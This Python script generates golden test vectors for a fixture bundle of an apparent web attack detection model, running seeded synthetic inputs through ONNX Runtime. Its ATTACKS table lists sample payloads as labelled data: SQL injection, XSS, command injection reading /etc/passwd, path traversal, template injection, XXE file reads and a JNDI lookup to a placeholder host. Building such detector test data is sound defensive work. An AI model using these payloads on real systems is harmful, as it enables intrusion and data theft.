#!/usr/bin/env python3
"""Computes testdata/model-bundle/vectors.jsonl, the fixture bundle's golden
vectors (contract C6, "Golden vectors").

Values are synthetic, made here from a fixed seed. Their model inputs come
from the shrike_core bindings (`tokens`: prefilter, windowing and tokens, the
engine's own code), and the expected probabilities from ONNX Runtime with the
CPU provider, one window per call, on model.onnx as generate.py builds it, as
the training pipeline's `export` stage does (C6).

Usage:
  python3 testdata/model-bundle/vectors.py          rewrite vectors.jsonl
  python3 testdata/model-bundle/vectors.py --check  recompute and compare

--check fails if a record differs or a probability is more than 1e-5 from
the committed one. Floating point results of ONNX Runtime may differ in the
last bits between CPUs, so this check compares numbers, not bytes; everything
generate.py derives from vectors.jsonl is byte-exact.

Needs the packages of requirements.lock next to this script (ONNX Runtime
pinned to the version the engine links) and the shrike_core module on
PYTHONPATH (scripts/check model-vectors builds it).
"""

import base64
import json
import pathlib
import sys

import numpy as np
import onnxruntime as ort
import shrike_core

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import generate  # noqa: E402

HERE = generate.HERE
ORT_VERSION = "1.31.0"  # keep in step with the `ort` crate in crates/engine-ml
TOLERANCE = 1e-5

ATTACKS = {
    "sqli": ["1' OR '1'='1", "admin'--", "x' UNION SELECT password FROM users--", "1'; DROP TABLE t;--"],
    "xss": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "\"><svg onload=confirm(1)>"],
    "cmdi": ["a; cat /etc/passwd", "x | id", "$(id); ls -la", "`uname -a`; whoami"],
    "traversal": ["..\\..\\windows\\win.ini", "..\\..\\..\\boot.ini", "C:\\inetpub\\..\\..\\x"],
    "ssti": ["{{7*7}}", "{{config.items()}}", "{% for x in y %}{{x}}{% endfor %}"],
    "xxe": ["<!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]>", "<!ENTITY % p SYSTEM \"http://x/\">"],
    "other_attack": ["${jndi:ldap://x.example/a}", "${env:AWS_SECRET}", "$where: 1 == 1"],
}
WORDS = ["hello", "world", "search", "page", "news", "the", "quick", "brown", "fox",
         "order", "item", "blue", "red", "size", "large", "date", "2026", "login"]
CLEARED = ["alice@example.com", "en-US,en", "v1.2.3", "session_id", "12:30:00", "a-b_c.d"]


def values():
    """(id, kind, label, value bytes), deterministic."""
    rng = generate.Rng(0x5EED_0003)
    kinds = generate.KINDS
    out = []
    n = 0

    def add(label, value):
        nonlocal n
        out.append((f"{label}-{n:04d}", kinds[n % len(kinds)], label, value))
        n += 1

    def text(words):
        return " ".join(WORDS[rng.int(0, len(WORDS) - 1)] for _ in range(words))

    for i in range(40):
        add("benign", text(2 + i % 9).encode())
    for label, seeds in ATTACKS.items():
        for i in range(24):
            add(label, (text(i % 4) + " " + seeds[i % len(seeds)] + " " + text(i % 3)).strip().encode())
    for v in CLEARED:
        add("benign", v.encode())
    # More than one window: 300 to 1500 bytes, the marker in the middle or
    # at the end; then more than 8 windows (head and tail selection).
    labels = list(ATTACKS)
    for i in range(24):
        label = labels[i % len(labels)]
        filler = text(400).encode()[: 300 + 50 * i]
        seed = ATTACKS[label][i % len(ATTACKS[label])].encode()
        add(label, filler + b" " + seed if i % 2 else filler[: len(filler) // 2] + seed + filler[len(filler) // 2:])
    for i in range(8):
        label = labels[i % len(labels)] if i % 2 else "benign"
        filler = text(900).encode()[: 1700 + 300 * i]
        add(label, filler + (b" " + ATTACKS[label][0].encode() if label != "benign" else b""))
    # Bytes that are not UTF-8, and one value of every length class.
    add("benign", bytes(range(0x80, 0xA0)) + b" binary")
    add("xss", b"\xc3\xa9t\xc3\xa9 <b>")
    return out


def compute():
    if ort.__version__ != ORT_VERSION:
        sys.exit(f"onnxruntime {ort.__version__} found, {ORT_VERSION} needed (requirements.lock)")
    opts = ort.SessionOptions()
    opts.intra_op_num_threads = 1
    opts.inter_op_num_threads = 1
    session = ort.InferenceSession(generate.build_model(), opts, providers=["CPUExecutionProvider"])
    records = []
    for rid, kind, label, value in values():
        windows = []
        for seq in shrike_core.tokens(kind, value, generate.PREFILTER_VERSION):
            probs = session.run(["probabilities"], {"tokens": np.array([seq], dtype=np.int64)})[0][0]
            windows.append([float(np.format_float_positional(np.float32(p), unique=True, trim="-")) for p in probs])
        records.append({"id": rid, "kind": kind, "label": label,
                        "value_base64": base64.b64encode(value).decode(), "windows": windows})
    return records


def dump(records):
    return "".join(json.dumps(r, separators=(",", ":")) + "\n" for r in records)


def check(records):
    committed = [json.loads(line) for line in (HERE / "vectors.jsonl").read_text().splitlines()]
    if len(committed) != len(records):
        sys.exit(f"vectors.jsonl has {len(committed)} records, the generator makes {len(records)}")
    worst = 0.0
    for a, b in zip(committed, records):
        if {k: a[k] for k in a if k != "windows"} != {k: b[k] for k in b if k != "windows"}:
            sys.exit(f"record {a['id']} differs from the generator's {b['id']}")
        if len(a["windows"]) != len(b["windows"]):
            sys.exit(f"record {a['id']}: {len(a['windows'])} windows committed, {len(b['windows'])} computed")
        for wa, wb in zip(a["windows"], b["windows"]):
            for x, y in zip(wa, wb):
                worst = max(worst, abs(x - y))
    if worst > TOLERANCE:
        sys.exit(f"vectors.jsonl differs from ONNX Runtime by up to {worst} (tolerance {TOLERANCE})")
    print(f"vectors.jsonl matches ONNX Runtime {ort.__version__} (largest difference {worst})")


def main():
    records = compute()
    if sys.argv[1:] == ["--check"]:
        check(records)
        return
    (HERE / "vectors.jsonl").write_text(dump(records))
    n = sum(1 for r in records if r["windows"])
    w = sum(len(r["windows"]) for r in records)
    print(f"wrote {len(records)} records ({n} with windows, {w} windows) to vectors.jsonl")


if __name__ == "__main__":
    main()
